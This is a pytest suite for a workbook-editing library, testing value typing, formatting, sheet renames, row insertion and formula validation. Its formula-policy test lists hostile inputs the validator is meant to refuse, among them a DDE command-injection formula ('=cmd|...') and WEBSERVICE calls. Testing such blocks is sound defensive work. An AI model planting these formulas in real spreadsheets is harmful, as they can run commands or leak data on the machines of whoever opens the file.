# SPDX-FileCopyrightText: 2026 Veyllo GmbH
# SPDX-License-Identifier: AGPL-3.0-or-later
# Additional permissions and terms under AGPL Section 7: see LICENSING.md
"""`vaf.edit_workbook` (vaf/core/workbook_edit.py): a list of operations applied to one load,
saved once, all or nothing, in the capped workbook worker.

The edits here run through the real worker unless a test says otherwise; the workbooks are
built with openpyxl and read back with openpyxl and `vaf.read_workbook`.
"""
import io
import json
import os
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

from workbook_packages import rewrite, saved

openpyxl = pytest.importorskip("openpyxl")

import vaf  # noqa: E402
from vaf.core import workbook_edit, workbook_pool, workbook_worker  # noqa: E402
from vaf.core.office_package import OfficeFileUnreadable  # noqa: E402
from vaf.core.workbook_edit import (WorkbookOperationError, check_operations,  # noqa: E402
                                    parse_range, prepare_formula, rewrite_references)

REPO = Path(__file__).resolve().parent.parent


@pytest.fixture(autouse=True)
def _workers_on(monkeypatch):
    monkeypatch.setenv("VAF_WORKBOOK_WORKERS", "auto")
    monkeypatch.setattr("vaf.core.memory_admission.host_mem_available_mb", lambda: 64_000)


def _book(data: bytes):
    return openpyxl.load_workbook(io.BytesIO(data), keep_links=True, rich_text=False)


def _measured() -> bytes:
    """The workbook of measurement 1: a sum below a column, a cross-sheet formula, a merge,
    row heights, a validation, a conditional format, a table, a sheet auto filter, a defined
    name, print titles, a freeze, two hyperlinks and a chart."""
    from openpyxl.chart import BarChart, Reference
    from openpyxl.formatting.rule import CellIsRule
    from openpyxl.workbook.defined_name import DefinedName
    from openpyxl.worksheet.datavalidation import DataValidation
    from openpyxl.worksheet.hyperlink import Hyperlink
    from openpyxl.worksheet.table import Table
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Data"
    ws["A1"], ws["B1"] = "Name", "Amount"
    for r in range(2, 11):
        ws.cell(r, 1, f"n{r}")
        ws.cell(r, 2, r)
    ws["B11"] = "=SUM(B2:B10)"
    ws["D1"] = "=Data!B2*2"
    ws.merge_cells("A13:B13")
    ws.row_dimensions[5].height = 30
    ws.row_dimensions[7].height = 40
    dv = DataValidation(type="whole", operator="greaterThan", formula1="0")
    dv.add("B2:B10")
    ws.add_data_validation(dv)
    ws.conditional_formatting.add("B2:B10", CellIsRule(operator="greaterThan",
                                                       formula=["$B$11/2"]))
    ws.add_table(Table(displayName="T1", ref="A1:B10"))
    ws.auto_filter.ref = "F1:G10"
    ws.freeze_panes = "A4"
    ws.print_title_rows = "1:3"
    ws["A8"].hyperlink = "https://example.com"
    ws["A9"].hyperlink = Hyperlink(ref="A9", location="Data!A1")
    other = wb.create_sheet("Other")
    other["A1"] = "=Data!B11+Data!B6"
    wb.defined_names["Total"] = DefinedName("Total", attr_text="Data!$B$11")
    chart = BarChart()
    chart.add_data(Reference(ws, min_col=2, min_row=1, max_row=10), titles_from_data=True)
    other.add_chart(chart, "C3")
    return saved(wb)


def _write(tmp_path, data: bytes, name: str = "book.xlsx") -> Path:
    folder = tmp_path / "home-ab12cd34"
    folder.mkdir(exist_ok=True)
    target = folder / name
    target.write_bytes(data)
    return target


def _new(*ops, **kwargs):
    return vaf.edit_workbook(None, list(ops), **kwargs)


# ---- AC 2: value typing --------------------------------------------------------------------

@pytest.mark.parametrize("value, kind, stored, number_format", [
    ("=SUM(1,2)", "f", "=SUM(1,2)", "General"),
    ("'=x", "s", "=x", "General"),
    ("'00123", "s", "00123", "General"),
    ("00123", "s", "00123", "General"),
    ("2026-03-01", "d", "2026-03-01T00:00:00", "mm-dd-yy"),
    ("2026-03-01T18:30", "d", "2026-03-01T18:30:00", "m/d/yy h:mm"),
    ("2026-02-30", "s", "2026-02-30", "General"),
    ("#N/A", "s", "#N/A", "General"),
    (12, "n", 12, "General"),
    (2.5, "n", 2.5, "General"),
    (True, "b", True, "General"),
])
def test_value_typing(value, kind, stored, number_format):
    """``=...`` a formula, ``'...`` literal text, a strict ISO date a date with the locale
    short date (id 14), text stays text (``00123`` too), numbers and booleans as given.
    MUTATION: treat ``'`` as literal - red; convert ``"00123"`` to a number - red."""
    edit = _new({"op": "set_values", "start": "A1", "values": [[value]]})
    cell = _book(edit.data).active["A1"]
    shown = cell.value.isoformat() if hasattr(cell.value, "isoformat") else cell.value
    if kind == "d":
        assert cell.is_date
    else:
        assert cell.data_type == kind
    assert shown == stored
    assert cell.number_format == number_format


def test_null_keeps_and_empty_clears_keeping_the_style(tmp_path):
    """``null`` leaves the cell as it is; ``""`` empties its value and keeps its style.
    MUTATION: let null empty the cell - red."""
    first = _new({"op": "set_values", "start": "A1", "values": [["keep", "clear"]]},
                 {"op": "format", "range": "A1:B1", "bold": True})
    target = _write(tmp_path, first.data)
    edit = vaf.edit_workbook(target, [{"op": "set_values", "start": "A1",
                                       "values": [[None, ""]]}])
    ws = _book(edit.data).active
    assert ws["A1"].value == "keep"
    assert ws["B1"].value is None and ws["B1"].font.b is True


def test_a_date_keeps_a_number_format_the_cell_has():
    edit = _new({"op": "format", "range": "A1", "number_format": "dd.mm.yyyy"},
                {"op": "set_values", "start": "A1", "values": [["2026-03-01"]]})
    assert _book(edit.data).active["A1"].number_format == "dd.mm.yyyy"


def test_a_flat_list_is_one_row():
    edit = _new({"op": "set_values", "start": "B2", "values": ["a", "b", 3]})
    ws = _book(edit.data).active
    assert [ws["B2"].value, ws["C2"].value, ws["D2"].value] == ["a", "b", 3]


# ---- format ---------------------------------------------------------------------------------

def test_format_changes_only_the_named_properties():
    """Font, fill, border and alignment are copied with the change, never replaced whole:
    a later italic keeps the bold and the size, a fill keeps the font. MUTATION: build a
    fresh Font instead of copying - red."""
    edit = _new({"op": "set_values", "start": "A1", "values": [["x", "y"]]},
                {"op": "format", "range": "A1:B1", "bold": True, "font_size": 14,
                 "font_color": "#FF0000"},
                {"op": "format", "range": "A1", "italic": True, "fill": "#D9D9D9",
                 "align": "center", "wrap": True},
                {"op": "format", "range": "A1", "valign": "top", "border": "thin",
                 "border_color": "#0000FF"})
    cell = _book(edit.data).active["A1"]
    assert (cell.font.b, cell.font.i, cell.font.sz) == (True, True, 14)
    assert cell.font.color.rgb == "FFFF0000"
    assert cell.fill.fgColor.rgb == "FFD9D9D9"
    assert (cell.alignment.horizontal, cell.alignment.vertical, cell.alignment.wrap_text) == (
        "center", "top", True)
    for side in (cell.border.left, cell.border.right, cell.border.top, cell.border.bottom):
        assert side.style == "thin" and side.color.rgb == "FF0000FF"


def test_whole_columns_format_the_used_part_and_widths_the_dimension(tmp_path):
    """``B:B`` formats B1 to the last used row and no further; ``column_width`` is the
    dimension, stored as Excel stores a width typed in characters (30 is 215 px).
    MUTATION: apply column_width to the first column only - red."""
    edit = _new({"op": "set_values", "start": "A1", "values": [[1, 2, 3]] * 4},
                {"op": "format", "range": "B:C", "bold": True, "column_width": 30},
                {"op": "format", "range": "2:2", "row_height": 30})
    ws = _book(edit.data).active
    assert ws["B4"].font.b and ws["C1"].font.b and not ws["A1"].font.b
    assert (5, 2) not in ws._cells
    group = ws.column_dimensions["B"]
    assert (group.min, group.max, group.width) == (2, 3, 30.7109375)
    assert ws.row_dimensions[2].height == 30
    model = vaf.read_workbook(_write(tmp_path, edit.data))
    assert [c.width_px for c in model.sheet.columns[1:3]] == [215, 215]


def test_merge_keeps_the_top_left_and_unmerge_takes_the_touching_merges(tmp_path):
    edit = _new({"op": "set_values", "start": "A1", "values": [["title", "lost"]]},
                {"op": "format", "range": "A1:C1", "merge": True})
    ws = _book(edit.data).active
    assert [str(r) for r in ws.merged_cells.ranges] == ["A1:C1"]
    assert ws["A1"].value == "title"
    assert any("dropped the values of 1 cell;" in w for w in edit.warnings)
    again = vaf.edit_workbook(_write(tmp_path, edit.data),
                              [{"op": "format", "range": "B1", "merge": False}])
    assert not _book(again.data).active.merged_cells.ranges


# ---- sheets ---------------------------------------------------------------------------------

def test_add_sheet_and_freeze(tmp_path):
    edit = _new({"op": "add_sheet", "name": "Q2", "index": 0},
                {"op": "set_values", "sheet": "Q2", "start": "A1", "values": [["h"]]},
                {"op": "freeze", "sheet": "q2", "cell": "B3"})
    wb = _book(edit.data)
    assert wb.sheetnames == ["Q2", "Sheet1"] and edit.sheets == ["Q2", "Sheet1"]
    assert wb["Q2"].freeze_panes == "B3"
    unfrozen = vaf.edit_workbook(_write(tmp_path, edit.data),
                                 [{"op": "freeze", "sheet": "Q2", "cell": "A1"}])
    assert _book(unfrozen.data)["Q2"].freeze_panes is None


@pytest.mark.parametrize("name, why", [
    ("data", "already has a sheet"), ("History", "History"), ("a/b", "none of"),
    ("x" * 32, "1 to 31"), ("'q", "start or end"), ("", "1 to 31")])
def test_bad_sheet_names(name, why):
    """A name existing in another case, History, a forbidden character, 32 characters and a
    leading quote are refused. MUTATION: compare names case-sensitively - red."""
    with pytest.raises(WorkbookOperationError, match=why) as refused:
        _new({"op": "rename_sheet", "sheet": "Sheet1", "name": "Data"},
             {"op": "add_sheet", "name": "Other"},
             {"op": "rename_sheet", "sheet": "Other", "name": name})
    assert refused.value.index == 2 and refused.value.op == "rename_sheet"


def test_rename_rewrites_references(tmp_path):
    """``Data`` to ``Data 2026``: formulas on other sheets, the defined name, the chart's
    series and an internal hyperlink; an unqualified reference on the sheet itself stays.
    MUTATION: rename without rewriting the other sheets - red."""
    target = _write(tmp_path, _measured())
    edit = vaf.edit_workbook(target, [{"op": "rename_sheet", "sheet": "data",
                                       "name": "Data 2026"}])
    wb = _book(edit.data)
    assert wb.sheetnames == ["Data 2026", "Other"]
    assert wb["Other"]["A1"].value == "='Data 2026'!B11+'Data 2026'!B6"
    assert wb["Data 2026"]["B11"].value == "=SUM(B2:B10)"
    assert wb["Data 2026"]["D1"].value == "='Data 2026'!B2*2"
    assert wb.defined_names["Total"].attr_text == "'Data 2026'!$B$11"
    assert wb["Other"]._charts[0].series[0].val.numRef.f == "'Data 2026'!$B$2:$B$10"
    assert wb["Data 2026"]["A9"].hyperlink.location == "'Data 2026'!A1"
    assert "Other!A1" in edit.formula_cells and "'Data 2026'!D1" in edit.formula_cells


# ---- AC 6: insert_rows -----------------------------------------------------------------------

@pytest.fixture(scope="module")
def inserted(tmp_path_factory):
    folder = tmp_path_factory.mktemp("insert-ab12cd34")
    target = folder / "book.xlsx"
    target.write_bytes(_measured())
    # Module scope runs before the per-test guard that puts the queue registry back, so the
    # queue this edit registers is taken out here: a later test registers its own.
    from vaf.core import fair_queue
    with fair_queue._registry_lock:
        before = dict(fair_queue._registry)
    try:
        edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 6,
                                           "count": 2}])
    finally:
        with fair_queue._registry_lock:
            fair_queue._registry.clear()
            fair_queue._registry.update(before)
    return edit, _book(edit.data)


def test_insert_rows_moves_the_formulas(inserted):
    """The sum below the column grows with the inserted rows; the cross-sheet formula
    follows its cells; a reference above the insert stays."""
    _edit, wb = inserted
    assert wb["Data"]["B13"].value == "=SUM(B2:B12)"
    assert wb["Other"]["A1"].value == "=Data!B13+Data!B8"
    assert wb["Data"]["D1"].value == "=Data!B2*2"


def test_insert_rows_moves_the_merge(inserted):
    assert [str(r) for r in inserted[1]["Data"].merged_cells.ranges] == ["A15:B15"]


def test_insert_rows_moves_the_row_heights(inserted):
    dims = inserted[1]["Data"].row_dimensions
    assert dims[5].height == 30 and dims[9].height == 40 and not dims[7].height


def test_insert_rows_moves_the_validation(inserted):
    assert [str(d.sqref) for d in inserted[1]["Data"].data_validations.dataValidation] == [
        "B2:B12"]


def test_insert_rows_moves_the_conditional_format(inserted):
    ((cf, ),) = [list(inserted[1]["Data"].conditional_formatting)]
    assert str(cf.sqref) == "B2:B12"
    assert cf.rules[0].formula == ["$B$13/2"]


def test_insert_rows_moves_the_table(inserted):
    (table,) = inserted[1]["Data"].tables.values()
    assert table.ref == "A1:B12" and table.autoFilter.ref == "A1:B12"


def test_insert_rows_moves_the_auto_filter(inserted):
    assert inserted[1]["Data"].auto_filter.ref == "F1:G12"


def test_insert_rows_moves_the_defined_name(inserted):
    assert inserted[1].defined_names["Total"].attr_text == "Data!$B$13"


def test_insert_rows_keeps_print_titles_and_freeze_above(inserted):
    ws = inserted[1]["Data"]
    assert ws.print_title_rows == "$1:$3"
    assert ws.freeze_panes == "A4"


def test_insert_rows_moves_the_hyperlinks(inserted):
    ws = inserted[1]["Data"]
    links = {c.coordinate: (c.hyperlink.target, c.hyperlink.location)
             for row in ws.iter_rows() for c in row if c.hyperlink}
    assert links == {"A10": ("https://example.com", None), "A11": (None, "Data!A1")}
    # As saved: the link's ref is where the cell is now.
    with zipfile.ZipFile(io.BytesIO(inserted[0].data)) as zf:
        sheet = zf.read("xl/worksheets/sheet1.xml").decode()
    assert 'ref="A10"' in sheet and 'ref="A8"' not in sheet


def test_insert_rows_moves_the_chart_series(inserted):
    assert inserted[1]["Other"]._charts[0].series[0].val.numRef.f == "'Data'!$B$2:$B$12"


def test_insert_rows_names_what_it_did(inserted):
    edit = inserted[0]
    assert edit.changes == ['insert_rows: inserted 2 rows before row 6 of "Data"; moved 13 '
                            'cells and rewrote 5 references']
    assert edit.formula_cells == ["Data!B13", "Other!A1"]


def test_insert_moves_freeze_and_titles(tmp_path):
    """Inserting inside the frozen rows moves the freeze and grows the print titles.
    MUTATION: skip the freeze - red."""
    target = _write(tmp_path, _measured())
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 2,
                                       "count": 2}])
    ws = _book(edit.data)["Data"]
    assert ws.freeze_panes == "A6"
    assert ws.print_title_rows == "$1:$5"


def test_insert_past_last_row_refused():
    with pytest.raises(WorkbookOperationError, match="would pass row 1,048,576"):
        _new({"op": "set_values", "start": "A1048570", "values": [["x"]]},
             {"op": "insert_rows", "row": 1, "count": 10})


def test_insert_on_a_sparse_sheet_makes_no_cells():
    """openpyxl's insert_rows makes a cell for every position of the used range first; this
    move does not (a sheet holding A1 and XFD20 inserts without 327,680 cells)."""
    edit = _new({"op": "set_values", "start": "A1", "values": [["a"]]},
                {"op": "set_values", "start": "XFD20", "values": [["z"]]},
                {"op": "insert_rows", "row": 2, "count": 5})
    ws = _book(edit.data).active
    assert sorted(ws._cells) == [(1, 1), (25, 16384)]


# ---- AC 8: formulas --------------------------------------------------------------------------

@pytest.mark.parametrize("formula, why", [
    ("=SUM(B2", "parentheses"),
    ("=SUM(B2))", "not valid"),
    ("=1+", "ends with an operator"),
    ('="abc', "not valid"),
    ('=WEBSERVICE("https://x")', "WEBSERVICE"),
    ('=webService("https://x")', "WEBSERVICE"),
    ('=_xlfn.WEBSERVICE("https://x")', "WEBSERVICE"),
    ("='C:\\x\\[b.xlsx]S'!A1", "another workbook"),
    ("='C:\\x\\S'!A1", "file path"),
    ("=[1]S!A1", "another workbook"),
    ("=cmd|'/c calc'!A1", "DDE"),
    ('=IMAGE("u")', "IMAGE"),
    ("=RTD(1)", "RTD"),
    ("=CALL(1)", "CALL"),
    ("=LET(x,1,x)", "LET"),
    ("=LAMBDA(x,x)(1)", "LAMBDA"),
    ("=", "empty"),
    # Found by the fuzz test: openpyxl's tokenizer does not read "@" before a quoted name,
    # and Excel stores implicit intersection in another form, so "@" is refused.
    ("=@A1+1", "@ operator"),
    ("=-(@'It''s'!B7)", "not valid"),
    ("=WEBSERVICE (1)", "WEBSERVICE"),
])
def test_formula_syntax_and_policy(formula, why):
    """Refused before any worker starts, whatever the case and the spacing. MUTATION: drop
    the balance check - red; check the policy on the raw string - red (the literal case)."""
    with pytest.raises(WorkbookOperationError, match=why):
        check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


@pytest.mark.parametrize("formula", ['="WEBSERVICE"', '=LEN("=cmd|x")', "='a|b'!A1",
                                     "=Table1[Col]", "=SUM(Data!A:A)", '=IF(A1="[1]",1,2)'])
def test_a_refused_word_inside_a_literal_or_a_quoted_name_passes(formula):
    check_operations([{"op": "set_values", "start": "A1", "values": [[formula]]}])


def test_future_function_prefix():
    """XLOOKUP gets _xlfn., FILTER _xlfn._xlws., SUM nothing, and an already prefixed name
    stays. MUTATION: prefix every unknown name - red (MYUDF below)."""
    assert prepare_formula("=XLOOKUP(A1,B:B,C:C)") == ("=_xlfn.XLOOKUP(A1,B:B,C:C)", [])
    assert prepare_formula("=filter(A1:A3,B1:B3)") == ("=_xlfn._xlws.FILTER(A1:A3,B1:B3)", [])
    assert prepare_formula("=SUM(A1:A3)") == ("=SUM(A1:A3)", [])
    assert prepare_formula("=_xlfn.CONCAT(A1,B1)") == ("=_xlfn.CONCAT(A1,B1)", [])
    assert prepare_formula("=IF(A1,TEXTJOIN(\",\",1,B:B),0)")[0] == \
        "=IF(A1,_xlfn.TEXTJOIN(\",\",1,B:B),0)"
    edit = _new({"op": "set_values", "start": "A1", "values": [["=XLOOKUP(1,B:B,C:C)"]]})
    assert _book(edit.data).active["A1"].value == "=_xlfn.XLOOKUP(1,B:B,C:C)"


def test_unknown_function_warns():
    edit = _new({"op": "set_values", "start": "A1", "values": [["=MYUDF(1)"]]})
    assert _book(edit.data).active["A1"].value == "=MYUDF(1)"
    assert edit.warnings == ["Sheet1!A1: unknown function 'MYUDF': Excel may show #NAME? "
                             "(function names are written in English: SUM, not SUMME)"]


# ---- rewrite_references, by example (the fuzz test holds the rule) ---------------------------

@pytest.mark.parametrize("text, home, kwargs, expected", [
    ("=SUM(B2:B10)", "Data", {"insert": ("Data", 6, 2)}, "=SUM(B2:B12)"),
    ("=SUM(B2:B5)", "Data", {"insert": ("Data", 6, 2)}, "=SUM(B2:B5)"),
    ("=$B$7+B$8", "Data", {"insert": ("data", 6, 2)}, "=$B$9+B$10"),
    ("=A:A+3:7", "Data", {"insert": ("Data", 6, 2)}, "=A:A+3:9"),
    ("=Data!A1048576", "X", {"insert": ("Data", 6, 2)}, "=Data!#REF!"),
    ("=SUM(A2:A1048576)", "Data", {"insert": ("Data", 6, 2)}, "=SUM(A2:A1048576)"),
    ("=Other!B7", "Data", {"insert": ("Data", 6, 2)}, "=Other!B7"),
    ("='It''s'!B7+B7", "Data", {"insert": ("It's", 6, 1)}, "='It''s'!B8+B7"),
    ("=Total+T1[Col]+Sheet1:Sheet3!B9", "Data", {"insert": ("Data", 6, 2)},
     "=Total+T1[Col]+Sheet1:Sheet3!B9"),
    ('=INDIRECT("B9")+B9', "Data", {"insert": ("Data", 6, 2)}, '=INDIRECT("B9")+B11'),
    ("=A1:INDEX(B:B,3)", "Data", {"insert": ("Data", 1, 1)}, "=A2:INDEX(B:B,3)"),
    ("=Data!B1+data!C2+B3", "Other", {"rename": ("Data", "Data 2026")},
     "='Data 2026'!B1+'Data 2026'!C2+B3"),
    ("='Data 2026'!B1", "Other", {"rename": ("Data 2026", "Sales")}, "=Sales!B1"),
    ("=Data!B1", "Other", {"rename": ("Data", "Q1")}, "='Q1'!B1"),
    ("=Data!B1", "Other", {"rename": ("Data", "A1")}, "='A1'!B1"),
    ("Data!$B$11", None, {"insert": ("Data", 6, 2), "is_formula": False}, "Data!$B$13"),
    ("$B$11/2", "Data", {"insert": ("Data", 6, 2), "is_formula": False}, "$B$13/2"),
])
def test_rewrite_references_examples(text, home, kwargs, expected):
    assert rewrite_references(text, home, **kwargs) == expected


def test_rewrite_returns_the_same_object_when_nothing_applies():
    text = "=SUM(A1:A3)+Other!B9"
    assert rewrite_references(text, "Data", insert=("Data", 10, 1)) is text
    broken = '="abc&A1'
    assert rewrite_references(broken, "Data", insert=("Data", 1, 1)) is broken
    # Found by the fuzz test: "@" before a quoted name is not read, so it is left as it is.
    unread = "=@'It''s'!B7"
    assert rewrite_references(unread, "Data", rename=("It's", "Q 1")) is unread


# ---- parse_range -----------------------------------------------------------------------------

@pytest.mark.parametrize("text, area", [
    ("A1", (1, 1, 1, 1, "cell")), ("$b$2", (2, 2, 2, 2, "cell")),
    ("C3:A1", (1, 1, 3, 3, "range")), ("XFD1048576", (16384, 1048576, 16384, 1048576, "cell")),
    ("B:D", (2, 1, 4, 1048576, "cols")), ("3:5", (1, 3, 16384, 5, "rows")),
])
def test_parse_range_accepts(text, area):
    assert tuple(parse_range(text)) == area


@pytest.mark.parametrize("text", ["A0", "XFE1", "A1048577", "A01", "A1:CV00000010000", "A",
                                  "1", "A1:", "A$", "", "A" * 65, "R1C1", "A1 B2"])
def test_parse_range_refuses(text):
    """Never openpyxl's range_boundaries, which reads A1:CV00000010000 as 1,000,000 cells."""
    with pytest.raises(ValueError):
        parse_range(text)


# ---- AC 9: all or nothing ----------------------------------------------------------------

@pytest.mark.parametrize("third, why", [
    ({"op": "format", "range": "A1", "colour": "#000000"}, "unknown field 'colour'"),
    ({"op": "format", "range": "A1", "fill": "grey"}, "fill must be a colour"),
    ({"op": "format", "range": "A0", "bold": True}, "not an A1 cell"),
    ({"op": "set_values", "start": "XFE1", "values": [[1]]}, "past the last column"),
    ({"op": "format", "range": "A1:Z5000", "bold": True}, "at most 100,000 cells"),
    ({"op": "set_values", "sheet": "Nope", "start": "A1", "values": [[1]]}, "no sheet named"),
])
def test_operation_errors_name_index_and_save_nothing(tmp_path, third, why):
    """The third entry fails: "operation 3 (<op>): <reason>", and the file is unchanged.
    MUTATION: save after a failed op - red (the file would change)."""
    target = _write(tmp_path, saved(openpyxl.Workbook()))
    before = target.read_bytes()
    ops = [{"op": "set_values", "start": "A1", "values": [["x"]]},
           {"op": "format", "range": "A1", "bold": True}, third]
    with pytest.raises(WorkbookOperationError, match=why) as refused:
        vaf.edit_workbook(target, ops)
    assert str(refused.value).startswith(f"operation 3 ({third['op']}): ")
    assert refused.value.index == 2
    assert target.read_bytes() == before


def test_malformed_list_starts_no_worker(tmp_path, monkeypatch):
    """A list the checks refuse never reaches the queue or a worker. MUTATION: validate only
    in the worker - red."""
    started = []
    monkeypatch.setattr(workbook_pool, "_Worker",
                        lambda *a, **k: started.append(1) or pytest.fail("worker started"))
    monkeypatch.setattr(workbook_pool, "edit_package",
                        lambda *a, **k: started.append(2) or pytest.fail("edit dispatched"))
    target = _write(tmp_path, saved(openpyxl.Workbook()))
    for bad in ([], [{}], "ops", [{"op": "format", "range": "A1"}],
                [{"op": "set_values", "start": "A1", "values": [["=SUM("]]}]):
        with pytest.raises(WorkbookOperationError):
            vaf.edit_workbook(target, bad)
    assert started == []


def test_a_cell_inside_a_merge_is_refused():
    with pytest.raises(WorkbookOperationError, match="inside the merged cells A1:B1"):
        _new({"op": "format", "range": "A1:B1", "merge": True},
             {"op": "set_values", "start": "B1", "values": [["x"]]})


# ---- AC 10: in the worker ---------------------------------------------------------------------

def test_edit_runs_in_worker(tmp_path, monkeypatch):
    """With the worker on, this process makes no openpyxl load and no zip of the package
    during the edit. MUTATION: call open_workbook(mode="edit") in edit_workbook - red."""
    target = _write(tmp_path, _measured())
    loads = []
    real = openpyxl.load_workbook
    monkeypatch.setattr(openpyxl, "load_workbook", lambda *a, **k: loads.append(1) or real(*a, **k))
    monkeypatch.setattr(workbook_edit, "_edit_local",
                        lambda *a, **k: pytest.fail("edited in this process"))
    edit = vaf.edit_workbook(target, [{"op": "insert_rows", "sheet": "Data", "row": 6}])
    assert loads == []
    assert _book(edit.data)["Data"]["B12"].value == "=SUM(B2:B11)"


def test_in_process_escape_hatch(tmp_path, monkeypatch):
    """``workbook_workers`` 0 runs the same body here and gives the same result."""
    target = _write(tmp_path, _measured())
    ops = [{"op": "insert_rows", "sheet": "Data", "row": 6, "count": 2},
           {"op": "set_values", "sheet": "Data", "start": "A6", "values": [["new", 5]]}]
    through = vaf.edit_workbook(target, ops)
    monkeypatch.setenv("VAF_WORKBOOK_WORKERS", "0")
    started = []
    monkeypatch.setattr(workbook_pool, "_Worker", lambda *a, **k: started.append(1))
    local = vaf.edit_workbook(target, ops)
    assert started == []
    assert (local.changes, local.formula_cells, local.readback, local.sheets) == (
        through.changes, through.formula_cells, through.readback, through.sheets)
    assert _book(local.data)["Data"]["B13"].value == _book(through.data)["Data"]["B13"].value


def test_oversized_save_refused(tmp_path):
    """A save over ``max_bytes`` is refused as too large, in the worker. MUTATION: drop the
    max_out check - red."""
    noise = [[os.urandom(15_000).hex()] for _ in range(3)]
    with pytest.raises(OfficeFileUnreadable, match="too large to save here") as refused:
        _new({"op": "set_values", "start": "A1", "values": noise}, max_bytes=20_000)
    assert refused.value.reason == "too_large"


# ---- AC 11: out of protocol --------------------------------------------------------------------

def _good_answer():
    return {"sheets": ["Sheet1"], "changes": ["set_values: wrote 1 cell"],
            "formula_cells": [], "formula_count": 0, "lost": [], "warnings": [],
            "readback": "", "size": 5, "source_format": "xlsx",
            "recalc": {"state": "skipped", "engine": "", "reason": "skipped", "formulas": 0,
                       "calculated": 0, "cached": 0, "not_calculated": 0, "pending": 0,
                       "not_calculated_refs": [], "errors": [], "errors_more": 0}}


@pytest.mark.parametrize("change, frame", [
    ({"lost": ["everything"]}, b"12345"),
    ({"changes": [1]}, b"12345"),
    ({"readback": "x" * 2_001}, b"12345"),
    ({"readback": "no framing\n"}, b"12345"),
    ({"source_format": "xls"}, b"12345"),
    ({"size": 6}, b"12345"),
    ({"extra": 1}, b"12345"),
    ({"recalc": {"state": "calculated"}}, b"12345"),
    ({}, b"x" * 30_000),
])
def test_edit_answer_out_of_protocol(monkeypatch, change, frame):
    """A worker answer of any other shape, a size not matching the raw frame, or a raw frame
    over ``max_out`` ends the worker and raises ReaderUnavailable. MUTATION: accept unknown
    lost codes - red; skip the size compare - red."""
    answer = {**_good_answer(), **change}
    started = []
    real_init = workbook_pool._Worker.__init__

    def init(worker, *a, **k):
        started.append(worker)
        real_init(worker, *a, **k)

    def ask(worker, request, package=None, limit=workbook_worker.FRAME_MAX, more=None):
        worker._answered_at = 0
        return {"edited": answer}

    def raw(worker, limit):
        if len(frame) > limit:
            raise worker.out_of_protocol()
        return frame

    monkeypatch.setattr(workbook_pool._Worker, "__init__", init)
    monkeypatch.setattr(workbook_pool._Worker, "ask", ask)
    monkeypatch.setattr(workbook_pool._Worker, "raw_frame", raw)
    with pytest.raises(RuntimeError, match="answered out of protocol"):
        _new({"op": "set_values", "start": "A1", "values": [[1]]}, readback_chars=2_000,
             max_bytes=20_000)
    assert started[0].killed == "protocol"


def test_a_raw_frame_over_its_bound_is_out_of_protocol(monkeypatch):
    """The real reader: a frame whose length passes ``max_out`` is refused before it is
    read."""
    real = workbook_pool._Worker.raw_frame
    monkeypatch.setattr(workbook_pool._Worker, "raw_frame",
                        lambda worker, limit: real(worker, 10))
    with pytest.raises(RuntimeError, match="answered out of protocol"):
        _new({"op": "set_values", "start": "A1", "values": [[1]]})


def test_a_failed_operation_crosses_as_its_text():
    with pytest.raises(WorkbookOperationError) as refused:
        _new({"op": "set_values", "start": "A1", "values": [[1]]},
             {"op": "set_values", "sheet": "Nope", "start": "A1", "values": [[1]]})
    assert str(refused.value).startswith("operation 2 (set_values): no sheet named 'Nope'")
    assert refused.value.index == 1 and refused.value.op == "set_values"


# ---- AC 12: readback -----------------------------------------------------------------------

def test_readback_rows_and_locale(monkeypatch):
    """The rows of the last row-touching operation, at most 31, in en with ISO dates, from
    the saved bytes, within readback_chars; the continuation names the sheet and the row.
    MUTATION: read back the input bytes - red (the new values would be missing); pass a
    German locale - red."""
    rows = [[f"r{n}", 1798.25, "2026-03-01"] for n in range(1, 61)]
    edit = _new({"op": "set_values", "start": "A1", "values": rows},
                {"op": "set_values", "start": "A10", "values": [["changed"]]},
                readback_chars=6_000)
    text = edit.readback
    assert len(text) <= 6_000
    assert text.startswith(workbook_edit_framing())
    lines = text.splitlines()
    shown = [line for line in lines if line[:1].isdigit()]
    assert shown[0].startswith("10 | changed | 1798.25 | 3/1/2026 [2026-03-01]")
    assert all(line.split(" | ")[0].isdigit() and 10 <= int(line.split(" | ")[0]) <= 10
               for line in shown)
    assert "in en" in text


def test_readback_is_of_the_saved_bytes(tmp_path):
    """The readback shows the workbook as saved, not as it was read. MUTATION: render the
    input bytes - red."""
    target = _write(tmp_path, _new({"op": "set_values", "start": "A1",
                                    "values": [["old"], ["kept"]]}).data)
    edit = vaf.edit_workbook(target, [{"op": "set_values", "start": "A1",
                                       "values": [["new"]]}])
    rows = [line for line in edit.readback.splitlines() if line[:1].isdigit()]
    assert rows == ["1 | new"]


def workbook_edit_framing():
    from vaf.core.workbook_model import TEXT_FRAMING
    return TEXT_FRAMING + "\n"


@pytest.mark.parametrize("width", [80, 400])
def test_readback_continuation_is_parseable(width):
    """Rows after the readback, cut by the budget (400) or past the 31 rows asked (80), end
    with one line naming the sheet and the next row to ask read_file for. MUTATION: drop the
    appended continuation - red (80)."""
    rows = [[f"row {n} " + "x" * width] for n in range(1, 41)]
    edit = _new({"op": "set_values", "start": "A1", "values": rows})
    last = edit.readback.splitlines()[-1]
    assert last.startswith("[Rows ") and last.endswith(".]"), last
    import re
    found = re.search(r'sheet=("Sheet1"), start_line=(\d+)\.', last)
    assert found and json.loads(found.group(1)) == "Sheet1"
    shown = [int(line.split(" | ")[0]) for line in edit.readback.splitlines()
             if line[:1].isdigit()]
    assert int(found.group(2)) == shown[-1] + 1
    assert len(edit.readback) <= 4_000


def test_readback_failure_keeps_save(monkeypatch):
    """A readback that fails becomes a warning; the edit stands. MUTATION: fail the edit on
    a readback error - red."""
    monkeypatch.setenv("VAF_WORKBOOK_WORKERS", "0")
    from vaf.core import workbook_model

    def broken(*a, **k):
        raise OfficeFileUnreadable("not a valid Excel file")

    monkeypatch.setattr(workbook_model, "_workbook_text_local", broken)
    edit = _new({"op": "set_values", "start": "A1", "values": [["kept"]]})
    assert edit.readback == ""
    assert edit.warnings == ["the changed rows could not be shown here (not a valid Excel "
                             "file); the edit is saved"]
    assert _book(edit.data).active["A1"].value == "kept"


def test_readback_off():
    edit = _new({"op": "set_values", "start": "A1", "values": [["x"]]}, readback_chars=0)
    assert edit.readback == ""


